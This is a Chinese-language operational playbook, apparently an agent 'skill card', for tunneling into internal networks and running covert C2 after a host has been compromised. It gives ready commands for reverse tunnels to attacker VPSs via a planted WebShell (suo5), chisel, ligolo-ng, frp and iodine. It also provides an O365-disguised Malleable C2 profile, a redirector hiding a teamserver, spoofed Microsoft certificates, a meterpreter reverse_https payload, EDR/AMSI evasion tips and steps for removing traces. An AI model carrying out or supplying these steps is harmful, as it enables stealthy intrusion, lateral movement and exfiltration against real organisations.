---
name: tunnel-c2
aliases: ["内网端口怎么拉回本地", "只放443怎么进内网", "curl打内网一直超时", "上线了会话一直是空的", "socks5连不上"]
description: >-
  要进内网、要把内网端口拉回本机、WebShell 已上线但内网打不通时用。触发：目标只放行 443 或只放 53、
  curl 打内网回 timeout / 000、`channel 2: open failed: administratively prohibited`、
  `socks5 connection refused`、`tls: bad certificate`、C2 装了但 sessions 一直空。
  产出：一条实测可用的通道（监听地址 + 可达网段 + entry_kind 目标侧那一端 + 重建命令）。
group: postexp
chain_stage: ⑪ 拿权后·进内网
absorbed:
  - internal-tunnel
  - C2-COVERT-CHANNELS §2 隧道协议 / §4 代理链 / §7.5 出网条件→通道选型
  - network-tunneling / tunneling-and-pivoting
  - suo5-tunnel / chisel-tunnel / frp-tunnel / vps-reverse-shell
version: 1.0.0
---

# 隧道与 C2 通道（进内网）

## 一、触发信号

- 已控一台机（WebShell / RCE / 反弹 shell / SSH），但 `curl <内网IP>` 从本机打不通——本机不在那个网段。
- 出网被裁：只有 443 通、只有 53/udp 通、只有 SaaS 白名单（api.telegram.org / github.com / 对象存储）通。
- 报错文案：`timeout`、`Connection refused`、`no route to host`、`channel 2: open failed: administratively prohibited`、`tls: bad certificate`、`SOCKS5 connection failed`。
- 参数/返回码级信号：`ss -lntp` 有监听但 `curl -x` 返 `000`（链路断）；回 `403/401`（链路通、对端拒绝——这是好消息）。

## 二、判据

| 级别 | 判定 | 门槛 |
|---|---|---|
| `tunnel-confirmed` | 经隧道 `curl -x socks5h://127.0.0.1:<PORT> http://<INNER>/` 回 **200 且响应体 ≥100 字节**，并且 `entry_kind` 写明目标侧那一端 | 两项同时成立：通了 + 目标侧有落点 |
| `tunnel-unverified` | 服务端 `Listening` / 客户端 `Connected`，但打内网 0 字节、超时或只回 `000` | 只证明协议握上手，不证明能到内网 |
| `tunnel-hint` | 出网探测命中一类，链路未起；或只有本地 socks 端口没有目标侧 | 记探测结论与命中的那一类 |
| `false-positive` | 只在自有 VPS 开的 socks、frp 服务端、代理池——目标侧什么都没接 | `entry_kind=self-only`，不算突破，不进报告 |

硬门槛：`entry_kind` 必须命中 `target-http`（经目标 WebShell/HTTP）、`target-outbound`（目标主动连出到我们）、`target-agent`（经目标已控进程转发）之一。只写"我这边 1080 起来了"一律按 `false-positive` 记。

## 三、命令

### 3.1 出网四探（按目标实际能出什么填，不按我们想用什么填）

```bash
for p in 443 80 22 7000; do timeout 3 bash -c "echo >/dev/tcp/<VPS>/$p" 2>/dev/null && echo "TCP $p open" || echo "TCP $p shut"; done
nc -zvu -w3 <VPS> 53 && echo "UDP53 open"                      # 必须 udp，只测 tcp 会误判 DNS 不通
dig @<VPS> t1.<DOMAIN> +short +time=3 +tries=1                 # 判"只放 DNS"
curl -s -o /dev/null -w 'tg:%{http_code}\n' --max-time 5 https://api.telegram.org
curl -s -o /dev/null -w 'gh:%{http_code}\n' --max-time 5 https://api.github.com   # 判 SaaS 白名单
```

### 3.2 选型表

| 出网条件 | 首选 | 备选 | 常态带宽 | 起链判据 |
|---|---|---|---|---|
| 只有 HTTP/HTTPS（有马） | `suo5`（走已有马，不落新文件） | chisel over TLS | 1–10 MB/s | `curl -x socks5h://` 回 200 |
| 443 通、可落地可执行 | `chisel` / `frp` over TLS | wstunnel(WSS) | 2–50 MB/s | 客户端 `Connected` + socks 通 |
| 要扫整段、要 UDP/ICMP | `ligolo-ng`（tun 设备，最接近真实路由） | ssh -D + proxychains | 10–100 MB/s | `ip route get <INNER>` 显示 `dev ligolo` |
| 只放 UDP 53 | `iodine`（须自建权威 NS） | dnscat2 | 3–5 KB/s | `ip a` 出现 `dns0` 且 `ping 10.11.11.1` 通 |
| 只放 SaaS 白名单 | TG Bot `getUpdates` 长轮询 | Gist / Discord / S3 队列 | 文本 1–3 KB/s | `getUpdates` 里拿到指令 |
| 完全无出网 | 找双网卡跳板做内网反连 | socat 端口落地 | 看内网 | 跳板上能出网才算有解 |

### 3.3 suo5（首选：复用已上线的马）

```bash
./suo5 -t http://<TARGET>/upload/shell.jsp -l 127.0.0.1:1080 --auth '<PASS>' --debug
# 用 socks5h（域名在目标侧解析）；socks5 是本地解析，内网域名必失败
curl -x socks5h://127.0.0.1:1080 -s -o /dev/null -w '%{http_code} %{size_download}\n' --max-time 10 http://<INNER>/
```

### 3.4 chisel（443 通 + 可落地）

```bash
# VPS
./chisel server --reverse --socks5 -p 443 --auth '<USER>:<PASS>' --tls-cert /etc/ssl/<DOMAIN>.crt --tls-key /etc/ssl/<DOMAIN>.key
# 目标（Linux / Windows 同名参数）；单端口改为 R:13389:127.0.0.1:3389
./chisel client --auth '<USER>:<PASS>' https://<VPS>:443 R:socks
curl -x socks5h://127.0.0.1:1080 -s -o /dev/null -w '%{http_code}\n' --max-time 10 http://<INNER>/
```

### 3.5 ligolo-ng（要扫网段、要 UDP/ICMP）

```bash
sudo ip tuntap add user "$(whoami)" mode tun ligolo && sudo ip link set ligolo up
./proxy -selfcert -laddr 0.0.0.0:11601                     # 攻击机
./agent -connect <VPS>:11601 -ignore-cert                  # 目标
# proxy console：session → ifconfig（记全部网段）→ start
sudo ip route add 10.10.10.0/24 dev ligolo && ip route get 10.10.10.20      # 判据：dev ligolo
```

### 3.6 frp（稳定长连 + 固定端口映射）

```ini
# VPS: /etc/frp/frps.ini
[common]
bind_port = 7000
token = <TOKEN>
allow_ports = 10000-10100
```
```ini
# 目标: frpc.ini
[common]
server_addr = <VPS>
server_port = 7000
token = <TOKEN>
[socks]
type = tcp
remote_port = 10180
plugin = socks5
plugin_user = <USER>
plugin_passwd = <PASS>
```
```bash
./frps -c /etc/frp/frps.ini
curl -x socks5h://127.0.0.1:10180 -s -o /dev/null -w '%{http_code}\n' --max-time 10 http://<INNER>/
```

### 3.7 iodine（只放 53 时的唯一解）

```bash
# VPS：先让 t1.<DOMAIN> 的 NS 指向本机
sudo iodined -f -c -P '<PASS>' 10.11.11.1 t1.<DOMAIN>
sudo iodine -f -P '<PASS>' -M 1200 t1.<DOMAIN>              # 目标
ssh -D 1080 -N -f root@10.11.11.1                           # 隧道内再转 socks
curl -x socks5h://127.0.0.1:1080 -s -o /dev/null -w '%{http_code}\n' --max-time 20 http://<INNER>/
```

### 3.8 落库（写成可复用的一行）

```bash
printf '| 通道 | 监听 | 可达网段 | entry_kind | 目标侧落点 | 重建命令 |\n|---|---|---|---|---|---|\n' >> <RUN>/02-tunnel.md
printf '| suo5 | 127.0.0.1:1080 | 10.10.10.0/24 | target-http | http://<TARGET>/upload/shell.jsp | ./suo5 -t ... -l 127.0.0.1:1080 |\n' >> <RUN>/02-tunnel.md
```

### 补充：offensive-c2-frameworks 的可执行细节

**要长期隐蔽回连（本卡 §四最后一行）时，C2 这一层要配的东西**

```text
# Malleable C2 profile 的核心几项（伪装成 O365 流量，抄结构别抄域名）
set sleeptime "60000";  set jitter "37";  set data_jitter "50";
https-certificate { set CN "outlook.office365.com"; set O "Microsoft Corporation"; set validity "365"; }
http-get { set uri "/owa/auth/logon.aspx /autodiscover/autodiscover.xml";
  client { metadata { base64url; prepend "session="; header "Cookie"; } }
  server { header "Server" "Microsoft-IIS/10.0"; header "X-Powered-By" "ASP.NET"; } }
http-post { set uri "/owa/service.svc"; client { id { base64url; prepend "token="; header "Cookie"; } } }
```

- 心跳纪律：`sleep 300 45`（300 s 基点 ±45% 抖动 = 165–435 s），抖动越高越难被 beacon 分析抓；`data_jitter` 让包长也别恒定。
- Beacon 选型：HTTP(S) 通用；DNS 低带宽高隐蔽（受限网络）；SMB/TCP 走内网不求出网。内网链路用命名管道串：`beacon> link 10.10.10.50 \\.\pipe\msagent_89`。
- **BOF 优于 spawn 子进程**：`x86_64-w64-mingw32-gcc -c bof.c -o bof.o` 再 `beacon> inline-execute bof.o`——不落子进程、不进 4688；同思路的 BOF 集合（situational-awareness / InlineWhispers / BOF_Collection）先 `armory install` 或手动编。
- Sliver 侧：`generate --http https://cdn.example.com --os windows --arch amd64 --seconds 60 --jitter 30`（还有 `--mtls`/`--wg`/`--dns`）；多人协作 `new-operator`；`portfwd add --bind 127.0.0.1:9050 --remote <INNER>:445` + `socks5 start` 当临时隧道。
- Havoc/Demon 的 sleep 混淆：Ekko / Zilean / Foliage（睡眠期间把 agent 内存加密）+ indirect syscalls + stack spoofing + 硬件断点式 AMSI/ETW 绕过（比内存 patch 更抗扫描）。

**重定向器（把 teamserver 藏在合法站点后面）**

```apache
RewriteCond %{HTTP_USER_AGENT} (curl|wget|python|scanner|nikto|nmap) [NC]
RewriteRule ^.*$ https://www.microsoft.com/ [L,R=302]
RewriteCond %{REQUEST_URI} ^/owa/auth/logon\.aspx$ [OR]
RewriteCond %{REQUEST_URI} ^/owa/service\.svc$
RewriteRule ^.*$ https://<TEAMSERVER>:443%{REQUEST_URI} [P,L]
RewriteRule ^.*$ https://www.microsoft.com/ [L,R=302]
```

只有命中 profile 里那几个 URI 才转发，其余（含扫描器 UA）全 302 到真站——注意 `%{HTTP_USER_AGENT}` 过滤要与你 implant 的 UA 对得上。

**域前置/域名借用**：外包 TLS SNI 是合法高信誉域，内层 `Host` 指向自己的 CDN 租户（`header "Host" "your-tenant.cdn-provider.net"`）；域名借用 = 找信任域下悬空 CNAME/A 记录（`asset-family-expansion` 的接管面）。

**DNS C2 的 DNS 侧准备**：`dns.<DOMAIN> NS ns1.<DOMAIN>` → `ns1 A <VPS>`；验证 `dig A test.dns.<DOMAIN> @8.8.8.8` 能到自己的服务器，再起 listener（CS 的 Beacon DNS / `sliver > dns --domains dns.<DOMAIN>`）。implant 侧走 DoH 解析可让本地 DNS 日志看不到。

**证书**：`certbot certonly --standalone -d cdn-static.example.com` 拿真证书；内部重定向器用自签但把 subject 对齐伪装目标（`-subj "/O=Microsoft Corporation/CN=outlook.office365.com"` + `subjectAltName`），CS 用 `openssl pkcs12` + `keytool -importkeystore` 导入；`StagerVerifySSLCert=true` 配 `HandlerSSLCert` 可防中间设备劫持 stage。

**msfvenom/handler 一条对照**：staged 小但要多一次 staging 握手（易被流量设备抓到），OPSEC 优先 stageless——`-p windows/x64/meterpreter_reverse_https LHOST=<VPS> LPORT=443 HttpUserAgent="Mozilla/5.0 …"`，handler 侧 `set ExitOnSession false` + `AutoRunScript post/windows/manage/migrate`。

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| socks5 通、内网有段可达 | 铺面：存活 / 端口 / 指纹 | `internal-pivot-scan` |
| 隧道 + 445/135 可达 | 用凭据打下一台 | `lateral-movement` |
| 隧道 + 88/389/636 可达 | 域内枚举与提权 | `ad-domain-dominance` |
| 只有 53 通道（KB/s 级） | 只搬凭据与样本 | `exfil` 的窄通道段 |
| 目标完全无出网 | 找双网卡/有出网权的主机当出口 | `host-topology-recon` |
| 隧道被 WAF 掐（马被识别） | 换马型/内存马再建 | `memory-shell-implant`、`av-edr-evasion` |
| 要长期隐蔽回连 | 上正式 C2（Sliver/Havoc/CS mTLS profile） | 本卡 §3.2 换通道 |

## 五、常见假阴性（这几条最容易判成打不通）

1. **用 `socks5` 而不是 `socks5h`**：内网域名本地解析必然 `Could not resolve host`；换 `socks5h://`。反之 `socks5h` 失败也未必是隧道坏，先换 IP 直连再测。
2. **只测 TCP 53 判"DNS 不通"**：iodine 走 UDP，`nc -zv` 测的是 TCP，误判率极高。
3. **在 socks 上跑 nmap/gogo 原始包扫描**：SYN/ICMP 不走 socks，结果整段 `filtered`；改 `nmap -sT -Pn` 或把扫描器丢跳板机。
4. **`curl` 没加 `-m`**：经隧道首包可能压 30 s 以上（DNS 通道尤甚），默认超时前就断，误判链路死。
5. **MTU 塌陷**：能 ping 通但大包全丢。`ping -M do -s 1400 <INNER>` 判，塌了就调小 iodine MTU 或 chisel 换 WS。
6. **ligolo 忘了加路由 / tun 没 up**：`session` 有、`ifconfig` 有，但 `ip route get` 不走 ligolo，症状是"隧道好好的但打不通内网"。
7. **马被 WAF 拦成 200 空 body**：suo5 握手失败却看起来像成功，`--debug` 看真实回包长度，0 字节就是被拦。

## 六、清理与留痕

- 顺序：先断客户端 → 再断服务端 → 最后删本地监听与路由；反序会留半开连接。
- 关进程：`pkill -f 'suo5|chisel|frp[cs]|iodine|proxy -selfcert|agent -connect'`；拆 tun：`ip route del 10.10.10.0/24 dev ligolo; ip link del ligolo`。
- 目标侧清落地物：chisel/frpc/agent 二进制与 `frpc.log`；DNS 通道停 `iodined` 并撤临时 NS 记录。
- 每次重建/换端口在 `02-tunnel.md` **追加**一行，不覆盖旧行（旧行是链路演进证据）。
- 报告只认四个字段：监听地址、可达网段、entry_kind、重建命令。缺 entry_kind 的隧道等于没打通。

## 七、与相邻卡的分工

本卡只负责"把路修通"；路通之后打什么（资产面、凭据面、域面）全部交给下游卡，本卡不碰扫描与利用。
